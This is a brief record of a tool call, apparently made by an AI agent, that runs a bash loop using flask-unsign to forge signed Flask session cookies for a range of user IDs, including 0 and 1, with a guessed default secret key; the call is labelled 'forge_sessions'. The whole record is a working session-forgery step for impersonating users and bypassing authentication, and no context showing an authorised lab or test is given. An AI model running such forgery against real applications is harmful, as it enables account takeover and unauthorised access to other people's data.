# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0","command":"for uid in 1 0 2 10001 1337 999 10 100 1000; do echo \"uid=$uid:\"; flask-unsign --sign --cookie \"{\\\"user_id\\\": $uid}\" --secret 'your_secret_key'; done"},"identifier":"forge_sessions"}
```

